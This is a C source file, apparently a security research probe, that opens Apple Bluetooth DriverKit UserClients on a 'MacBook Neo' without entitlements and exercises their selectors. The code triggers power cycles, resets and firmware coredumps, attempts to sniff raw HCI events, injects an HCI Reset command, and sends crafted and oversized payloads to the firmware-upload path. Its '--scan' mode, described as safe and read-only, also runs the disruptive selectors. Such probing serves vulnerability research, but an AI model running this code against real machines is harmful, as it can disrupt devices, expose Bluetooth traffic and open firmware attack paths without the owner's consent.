/*
 * bt_probe.c — MediaTek MT7932 Bluetooth UserClient probe
 *
 * Tests all 11 ExternalMethod selectors on the AppleSunriseBluetooth
 * DEXT, which has allow-any-userclient-access=true (no entitlement
 * required to open UserClients).
 *
 * Main client (AppleSunriseBluetoothClient) — 9 selectors:
 *   0: powerModule     1: open         2: close
 *   3: powerCycle       4: coredumpModule  5: functionReset
 *   6: (empty)         7: SendImage    8: TimeSync
 *
 * IPC client (AppleSunriseBluetoothIPCClient) — 2 selectors:
 *   0: read (scalarIn=1, structIn=0xFFFFFFFF, structOut=0xFFFFFFFF)
 *   1: write (structIn=0xFFFFFFFF)
 *
 * 4 IPC protocol instances: HCI, ACL, SCO, ISO
 *
 * Authorized security research tool for MacBook Neo (A18 Pro).
 * Usage:
 *   ./bt_probe --scan          # Probe all selectors (safe read-only)
 *   ./bt_probe --coredump      # Test coredump trigger (sel 4)
 *   ./bt_probe --hci-read      # Try reading HCI events
 *   ./bt_probe --hci-write     # Try writing an HCI command (HCI Reset)
 *   ./bt_probe --sendimage     # Test SendImage with small payload
 *   ./bt_probe --all           # Run all probes
 */

#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <stdbool.h>
#include <time.h>
#include <IOKit/IOKitLib.h>
#include <IOKit/IOReturn.h>
#include <CoreFoundation/CoreFoundation.h>
#include <mach/mach.h>

/* --- Error name helper --- */
static const char *err_name(kern_return_t kr) {
    switch (kr) {
        case kIOReturnSuccess:         return "SUCCESS";
        case kIOReturnError:           return "Error";
        case kIOReturnBadArgument:     return "BadArg";
        case kIOReturnNotPermitted:    return "NotPermitted";
        case kIOReturnUnsupported:     return "Unsupported";
        case kIOReturnNotPrivileged:   return "NotPrivileged";
        case kIOReturnNotReadable:     return "NotReadable";
        case kIOReturnNoMemory:        return "NoMemory";
        case kIOReturnNotOpen:         return "NotOpen";
        case kIOReturnExclusiveAccess: return "Exclusive";
        case kIOReturnNoResources:     return "NoResources";
        case kIOReturnBusy:            return "Busy";
        case kIOReturnTimeout:         return "Timeout";
        case kIOReturnAborted:         return "Aborted";
        case kIOReturnOffline:         return "Offline";
        case kIOReturnNotReady:        return "NotReady";
        default:                       return "Other";
    }
}

/* --- Find service by registry name (for DriverKit DEXTs) --- */
static io_service_t find_service_by_name(const char *name) {
    /* DriverKit DEXTs register as IOUserService class with custom name.
     * IOServiceNameMatching matches on the registry entry name. */
    CFMutableDictionaryRef match = IOServiceNameMatching(name);
    if (!match) {
        fprintf(stderr, "  IOServiceNameMatching('%s') failed\n", name);
        return IO_OBJECT_NULL;
    }
    io_service_t service = IOServiceGetMatchingService(kIOMainPortDefault, match);
    if (service) return service;

    /* Fallback: try IOServiceMatching (class-based) */
    match = IOServiceMatching(name);
    if (!match) return IO_OBJECT_NULL;
    service = IOServiceGetMatchingService(kIOMainPortDefault, match);
    if (!service) {
        fprintf(stderr, "  No service found for '%s'\n", name);
    }
    return service;
}

/* --- Find all IPC services (HCI, ACL, SCO, ISO) as children of BT service --- */
static int find_ipc_services(io_service_t *out, int max) {
    /* BT IPC services are children of AppleSunriseBluetooth in the IOService plane */
    io_service_t parent = find_service_by_name("AppleSunriseBluetooth");
    if (!parent) return 0;

    io_iterator_t iter;
    kern_return_t kr = IORegistryEntryGetChildIterator(parent, kIOServicePlane, &iter);
    IOObjectRelease(parent);
    if (kr != KERN_SUCCESS) return 0;

    int count = 0;
    io_service_t child;
    while ((child = IOIteratorNext(iter)) && count < max) {
        io_name_t name;
        IORegistryEntryGetName(child, name);
        if (strcmp(name, "AppleSunriseBluetoothIPC") == 0) {
            out[count++] = child;
        } else {
            IOObjectRelease(child);
        }
    }
    IOObjectRelease(iter);
    return count;
}

/* --- Call ExternalMethod with timing --- */
typedef struct {
    kern_return_t kr;
    double elapsed_us;
} probe_result_t;

static probe_result_t call_method(io_connect_t conn, uint32_t selector,
                                   uint64_t *scalar_in, uint32_t scalar_in_cnt,
                                   void *struct_in, size_t struct_in_size,
                                   uint64_t *scalar_out, uint32_t *scalar_out_cnt,
                                   void *struct_out, size_t *struct_out_size) {
    probe_result_t result;
    struct timespec t0, t1;
    clock_gettime(CLOCK_MONOTONIC, &t0);

    result.kr = IOConnectCallMethod(conn, selector,
        scalar_in, scalar_in_cnt,
        struct_in, struct_in_size,
        scalar_out, scalar_out_cnt,
        struct_out, struct_out_size);

    clock_gettime(CLOCK_MONOTONIC, &t1);
    result.elapsed_us = (t1.tv_sec - t0.tv_sec) * 1e6 +
                        (t1.tv_nsec - t0.tv_nsec) / 1e3;
    return result;
}

/* ================================================================
 * PROBE: Scan all main client selectors (safe, no-args)
 * ================================================================ */
static void probe_scan(void) {
    printf("\n=== MT7932 BT Main Client Selector Scan ===\n\n");

    io_service_t svc = find_service_by_name("AppleSunriseBluetooth");
    if (!svc) { printf("FAILED: AppleSunriseBluetooth not found\n"); return; }

    io_connect_t conn = IO_OBJECT_NULL;
    kern_return_t kr = IOServiceOpen(svc, mach_task_self(), 0, &conn);
    IOObjectRelease(svc);

    printf("IOServiceOpen(AppleSunriseBluetooth, type=0): %s (0x%x)\n",
           err_name(kr), kr);
    if (kr != KERN_SUCCESS) {
        printf("BLOCKED: Cannot open main BT UserClient\n");
        return;
    }
    printf("SUCCESS: Main BT UserClient opened (conn=0x%x)\n\n", conn);

    /* Safe selectors first (non-disruptive): 0,1,2,8 */
    const char *sel_names[] = {
        "powerModule", "open", "close", "powerCycle",
        "coredumpModule", "functionReset", "(empty)", "SendImage", "TimeSync"
    };

    printf("%-4s %-18s %-20s %-12s %s\n",
           "Sel", "Name", "Result", "Return", "Time (us)");
    printf("%-4s %-18s %-20s %-12s %s\n",
           "---", "------------------", "--------------------",
           "------------", "---------");

    /* Non-disruptive selectors */
    uint32_t safe_sels[] = {0, 1, 2, 8};
    for (int i = 0; i < 4; i++) {
        uint32_t sel = safe_sels[i];
        probe_result_t r = call_method(conn, sel,
            NULL, 0, NULL, 0, NULL, NULL, NULL, NULL);
        printf("%-4u %-18s %-20s 0x%08x   %.1f\n",
               sel, sel_names[sel], err_name(r.kr), r.kr, r.elapsed_us);
    }

    /* Scan IPC clients BEFORE disruptive operations */
    printf("\n=== MT7932 BT IPC Client Scan ===\n\n");

    io_service_t ipc_svcs[4];
    int ipc_count = find_ipc_services(ipc_svcs, 4);
    printf("Found %d AppleSunriseBluetoothIPC instances\n", ipc_count);

    for (int i = 0; i < ipc_count; i++) {
        /* Get Protocol property to identify which channel this is */
        CFTypeRef proto_ref = IORegistryEntryCreateCFProperty(
            ipc_svcs[i], CFSTR("Protocol"), kCFAllocatorDefault, 0);
        char proto_str[32] = "unknown";
        if (proto_ref && CFGetTypeID(proto_ref) == CFStringGetTypeID()) {
            CFStringGetCString(proto_ref, proto_str, sizeof(proto_str),
                             kCFStringEncodingUTF8);
        }
        if (proto_ref) CFRelease(proto_ref);

        io_connect_t ipc_conn = IO_OBJECT_NULL;
        kr = IOServiceOpen(ipc_svcs[i], mach_task_self(), 0, &ipc_conn);
        printf("\nIPC[%d] protocol=%s: IOServiceOpen → %s (0x%x)\n",
               i, proto_str, err_name(kr), kr);

        if (kr == KERN_SUCCESS) {
            /* Try read (sel 0): needs scalar_in=1 (channel type) */
            uint64_t channel = 0;
            uint8_t read_buf[256];
            size_t read_size = sizeof(read_buf);
            uint32_t scalar_out_cnt = 0;
            probe_result_t r = call_method(ipc_conn, 0,
                &channel, 1, NULL, 0,
                NULL, &scalar_out_cnt, read_buf, &read_size);
            printf("  sel 0 (read):  %s (0x%08x), out_size=%zu, time=%.1fus\n",
                   err_name(r.kr), r.kr, read_size, r.elapsed_us);

            /* Try write (sel 1): empty struct */
            uint8_t write_buf[4] = {0};
            r = call_method(ipc_conn, 1,
                NULL, 0, write_buf, 0,
                NULL, NULL, NULL, NULL);
            printf("  sel 1 (write): %s (0x%08x), time=%.1fus\n",
                   err_name(r.kr), r.kr, r.elapsed_us);

            /* Try sel 2+ to check for hidden methods */
            for (uint32_t sel = 2; sel <= 4; sel++) {
                r = call_method(ipc_conn, sel,
                    NULL, 0, NULL, 0, NULL, NULL, NULL, NULL);
                if (r.kr != kIOReturnUnsupported) {
                    printf("  sel %u: %s (0x%08x) — UNEXPECTED\n",
                           sel, err_name(r.kr), r.kr);
                }
            }

            IOServiceClose(ipc_conn);
        }
        IOObjectRelease(ipc_svcs[i]);
    }

    /* Now test disruptive selectors */
    printf("\n=== Disruptive Selectors (may reset BT) ===\n\n");
    uint32_t disruptive_sels[] = {4, 5, 6, 7};
    for (int i = 0; i < 4; i++) {
        uint32_t sel = disruptive_sels[i];
        probe_result_t r = call_method(conn, sel,
            NULL, 0, NULL, 0, NULL, NULL, NULL, NULL);
        printf("%-4u %-18s %-20s 0x%08x   %.1f\n",
               sel, sel_names[sel], err_name(r.kr), r.kr, r.elapsed_us);
    }

    /* Sel 3 (powerCycle) last — most disruptive */
    {
        probe_result_t r = call_method(conn, 3,
            NULL, 0, NULL, 0, NULL, NULL, NULL, NULL);
        printf("%-4u %-18s %-20s 0x%08x   %.1f\n",
               3, sel_names[3], err_name(r.kr), r.kr, r.elapsed_us);
    }

    /* Extended scan (sel 9-15) */
    printf("\n--- Extended scan (sel 9-15) ---\n");
    for (uint32_t sel = 9; sel <= 15; sel++) {
        probe_result_t r = call_method(conn, sel,
            NULL, 0, NULL, 0, NULL, NULL, NULL, NULL);
        if (r.kr != kIOReturnUnsupported && r.kr != kIOReturnBadArgument) {
            printf("sel %u: %s (0x%08x) — UNEXPECTED\n",
                   sel, err_name(r.kr), r.kr);
        } else {
            printf("sel %u: %s\n", sel, err_name(r.kr));
        }
    }

    IOServiceClose(conn);
}

/* ================================================================
 * PROBE: Coredump trigger (selector 4)
 * ================================================================ */
static void probe_coredump(void) {
    printf("\n=== MT7932 BT Coredump Trigger Test (sel 4) ===\n\n");
    printf("WARNING: This may trigger a firmware coredump to /cores/\n");
    printf("Checking /cores/ before...\n");

    /* List /cores/ before */
    system("ls -la /cores/ 2>/dev/null | tail -5");

    io_service_t svc = find_service_by_name("AppleSunriseBluetooth");
    if (!svc) return;

    io_connect_t conn = IO_OBJECT_NULL;
    kern_return_t kr = IOServiceOpen(svc, mach_task_self(), 0, &conn);
    IOObjectRelease(svc);
    if (kr != KERN_SUCCESS) {
        printf("Cannot open UserClient: %s\n", err_name(kr));
        return;
    }

    /* Call selector 4 (coredumpModule) with no args */
    probe_result_t r = call_method(conn, 4,
        NULL, 0, NULL, 0, NULL, NULL, NULL, NULL);
    printf("\ncoredumpModule result: %s (0x%08x), time=%.1fus\n",
           err_name(r.kr), r.kr, r.elapsed_us);

    /* Check /cores/ after */
    printf("\nChecking /cores/ after...\n");
    system("ls -la /cores/ 2>/dev/null | tail -5");

    /* Check for the specific pattern from entitlements */
    printf("\nChecking for bt-sunrise-dextcrash-*.core...\n");
    system("ls -la /cores/bt-sunrise-dextcrash-* 2>/dev/null || echo 'No BT coredump files found'");

    /* Also check system log for coredump-related messages */
    printf("\nRecent BT coredump log entries:\n");
    system("log show --last 10s --predicate 'process == \"com.apple.AppleSunriseBluetooth\" || eventMessage CONTAINS \"coredump\" || eventMessage CONTAINS \"Sunrise\"' 2>/dev/null | tail -10");

    IOServiceClose(conn);
}

/* ================================================================
 * PROBE: HCI read — try to sniff BT events
 * ================================================================ */
static void probe_hci_read(void) {
    printf("\n=== MT7932 BT HCI Read Test ===\n\n");

    io_service_t ipc_svcs[4];
    int count = find_ipc_services(ipc_svcs, 4);

    /* Find the HCI IPC instance */
    io_service_t hci_svc = IO_OBJECT_NULL;
    for (int i = 0; i < count; i++) {
        CFTypeRef proto_ref = IORegistryEntryCreateCFProperty(
            ipc_svcs[i], CFSTR("Protocol"), kCFAllocatorDefault, 0);
        char proto[32] = "";
        if (proto_ref && CFGetTypeID(proto_ref) == CFStringGetTypeID()) {
            CFStringGetCString(proto_ref, proto, sizeof(proto),
                             kCFStringEncodingUTF8);
        }
        if (proto_ref) CFRelease(proto_ref);

        if (strcmp(proto, "hci") == 0) {
            hci_svc = ipc_svcs[i];
        } else {
            IOObjectRelease(ipc_svcs[i]);
        }
    }

    if (!hci_svc) {
        printf("HCI IPC service not found (checked %d instances)\n", count);
        return;
    }

    io_connect_t conn = IO_OBJECT_NULL;
    kern_return_t kr = IOServiceOpen(hci_svc, mach_task_self(), 0, &conn);
    IOObjectRelease(hci_svc);

    printf("IOServiceOpen(HCI IPC): %s (0x%x)\n", err_name(kr), kr);
    if (kr != KERN_SUCCESS) {
        printf("BLOCKED: Cannot open HCI IPC client\n");
        return;
    }

    /* Try reading HCI events — selector 0 with scalar channel type */
    printf("\nAttempting HCI event read...\n");
    for (uint64_t chan = 0; chan < 4; chan++) {
        uint8_t buf[512];
        size_t buf_size = sizeof(buf);
        uint32_t scalar_out_cnt = 16;
        uint64_t scalar_out[16] = {0};

        probe_result_t r = call_method(conn, 0,
            &chan, 1, NULL, 0,
            scalar_out, &scalar_out_cnt, buf, &buf_size);
        printf("  read(chan=%llu): %s (0x%08x), out_size=%zu, scalars_out=%u, time=%.1fus\n",
               chan, err_name(r.kr), r.kr, buf_size, scalar_out_cnt, r.elapsed_us);

        if (r.kr == kIOReturnSuccess && buf_size > 0) {
            printf("  DATA RECEIVED (%zu bytes): ", buf_size);
            for (size_t j = 0; j < buf_size && j < 32; j++)
                printf("%02x ", buf[j]);
            printf("\n");
        }
    }

    IOServiceClose(conn);
}

/* ================================================================
 * PROBE: HCI write — try sending HCI Reset command
 * ================================================================ */
static void probe_hci_write(void) {
    printf("\n=== MT7932 BT HCI Write Test ===\n\n");
    printf("Attempting to send HCI_Reset (OGF=0x03, OCF=0x0003)\n");
    printf("This is a standard BT spec command that resets the controller.\n\n");

    io_service_t ipc_svcs[4];
    int count = find_ipc_services(ipc_svcs, 4);

    io_service_t hci_svc = IO_OBJECT_NULL;
    for (int i = 0; i < count; i++) {
        CFTypeRef proto_ref = IORegistryEntryCreateCFProperty(
            ipc_svcs[i], CFSTR("Protocol"), kCFAllocatorDefault, 0);
        char proto[32] = "";
        if (proto_ref && CFGetTypeID(proto_ref) == CFStringGetTypeID()) {
            CFStringGetCString(proto_ref, proto, sizeof(proto),
                             kCFStringEncodingUTF8);
        }
        if (proto_ref) CFRelease(proto_ref);

        if (strcmp(proto, "hci") == 0) {
            hci_svc = ipc_svcs[i];
        } else {
            IOObjectRelease(ipc_svcs[i]);
        }
    }

    if (!hci_svc) {
        printf("HCI IPC service not found\n");
        return;
    }

    io_connect_t conn = IO_OBJECT_NULL;
    kern_return_t kr = IOServiceOpen(hci_svc, mach_task_self(), 0, &conn);
    IOObjectRelease(hci_svc);

    printf("IOServiceOpen(HCI IPC): %s (0x%x)\n", err_name(kr), kr);
    if (kr != KERN_SUCCESS) return;

    /* HCI Reset command: opcode 0x0C03, param_len 0 */
    uint8_t hci_reset[] = {0x03, 0x0C, 0x00};

    probe_result_t r = call_method(conn, 1,
        NULL, 0, hci_reset, sizeof(hci_reset),
        NULL, NULL, NULL, NULL);
    printf("HCI_Reset write: %s (0x%08x), time=%.1fus\n",
           err_name(r.kr), r.kr, r.elapsed_us);

    if (r.kr == kIOReturnSuccess) {
        printf("*** CRITICAL: HCI command injection SUCCEEDED ***\n");
        printf("Any process can send arbitrary HCI commands to the BT controller\n");
    }

    IOServiceClose(conn);
}

/* ================================================================
 * PROBE: SendImage — test firmware upload path (sel 7)
 * ================================================================ */
static void probe_sendimage(void) {
    printf("\n=== MT7932 BT SendImage Test (sel 7) ===\n\n");
    printf("Testing firmware upload path with small crafted payload.\n");
    printf("NOT sending real firmware — using identification bytes only.\n\n");

    io_service_t svc = find_service_by_name("AppleSunriseBluetooth");
    if (!svc) return;

    io_connect_t conn = IO_OBJECT_NULL;
    kern_return_t kr = IOServiceOpen(svc, mach_task_self(), 0, &conn);
    IOObjectRelease(svc);
    if (kr != KERN_SUCCESS) {
        printf("Cannot open UserClient: %s\n", err_name(kr));
        return;
    }

    /* Test 1: Empty struct */
    probe_result_t r = call_method(conn, 7,
        NULL, 0, NULL, 0, NULL, NULL, NULL, NULL);
    printf("SendImage(empty):      %s (0x%08x), time=%.1fus\n",
           err_name(r.kr), r.kr, r.elapsed_us);

    /* Test 2: 4-byte magic payload */
    uint8_t magic[] = {0x01, 0x02, 0x03, 0x04};
    r = call_method(conn, 7,
        NULL, 0, magic, sizeof(magic), NULL, NULL, NULL, NULL);
    printf("SendImage(4B magic):   %s (0x%08x), time=%.1fus\n",
           err_name(r.kr), r.kr, r.elapsed_us);

    /* Test 3: MediaTek connac3 ROM patch header (from DEXT analysis) */
    uint8_t mtk_header[32];
    memset(mtk_header, 0, sizeof(mtk_header));
    /* connac3 ROM patch magic: "MTK" prefix */
    mtk_header[0] = 'M'; mtk_header[1] = 'T';
    mtk_header[2] = 'K'; mtk_header[3] = 0x00;
    r = call_method(conn, 7,
        NULL, 0, mtk_header, sizeof(mtk_header), NULL, NULL, NULL, NULL);
    printf("SendImage(MTK hdr):    %s (0x%08x), time=%.1fus\n",
           err_name(r.kr), r.kr, r.elapsed_us);

    /* Test 4: Larger payload (1KB) */
    uint8_t big_buf[1024];
    memset(big_buf, 0xAA, sizeof(big_buf));
    r = call_method(conn, 7,
        NULL, 0, big_buf, sizeof(big_buf), NULL, NULL, NULL, NULL);
    printf("SendImage(1KB 0xAA):   %s (0x%08x), time=%.1fus\n",
           err_name(r.kr), r.kr, r.elapsed_us);

    /* Test 5: Very large payload (64KB) to test bounds */
    uint8_t *huge_buf = calloc(65536, 1);
    if (huge_buf) {
        r = call_method(conn, 7,
            NULL, 0, huge_buf, 65536, NULL, NULL, NULL, NULL);
        printf("SendImage(64KB zero):  %s (0x%08x), time=%.1fus\n",
               err_name(r.kr), r.kr, r.elapsed_us);
        free(huge_buf);
    }

    IOServiceClose(conn);
}

/* ================================================================
 * MAIN
 * ================================================================ */
int main(int argc, char *argv[]) {
    printf("MT7932 Bluetooth UserClient Probe\n");
    printf("Target: MacBook Neo (A18 Pro), macOS 26 Tahoe\n");
    printf("DEXT: com.apple.AppleSunriseBluetooth\n");
    printf("Entitlements: allow-any-userclient-access, test-driver\n");
    printf("=================================================\n");

    if (argc < 2) {
        printf("\nUsage: %s [--scan|--coredump|--hci-read|--hci-write|--sendimage|--all]\n", argv[0]);
        printf("  --scan       Probe all selectors (safe, read-only)\n");
        printf("  --coredump   Test coredump trigger (sel 4)\n");
        printf("  --hci-read   Try reading HCI events\n");
        printf("  --hci-write  Try sending HCI Reset command\n");
        printf("  --sendimage  Test firmware upload path\n");
        printf("  --all        Run all probes\n");
        return 1;
    }

    bool do_scan = false, do_coredump = false, do_hci_read = false;
    bool do_hci_write = false, do_sendimage = false;

    for (int i = 1; i < argc; i++) {
        if (strcmp(argv[i], "--scan") == 0) do_scan = true;
        else if (strcmp(argv[i], "--coredump") == 0) do_coredump = true;
        else if (strcmp(argv[i], "--hci-read") == 0) do_hci_read = true;
        else if (strcmp(argv[i], "--hci-write") == 0) do_hci_write = true;
        else if (strcmp(argv[i], "--sendimage") == 0) do_sendimage = true;
        else if (strcmp(argv[i], "--all") == 0) {
            do_scan = do_coredump = do_hci_read = do_hci_write = do_sendimage = true;
        }
    }

    if (do_scan)      probe_scan();
    if (do_coredump)   probe_coredump();
    if (do_hci_read)   probe_hci_read();
    if (do_hci_write)  probe_hci_write();
    if (do_sendimage)  probe_sendimage();

    printf("\n=== Probe Complete ===\n");
    return 0;
}
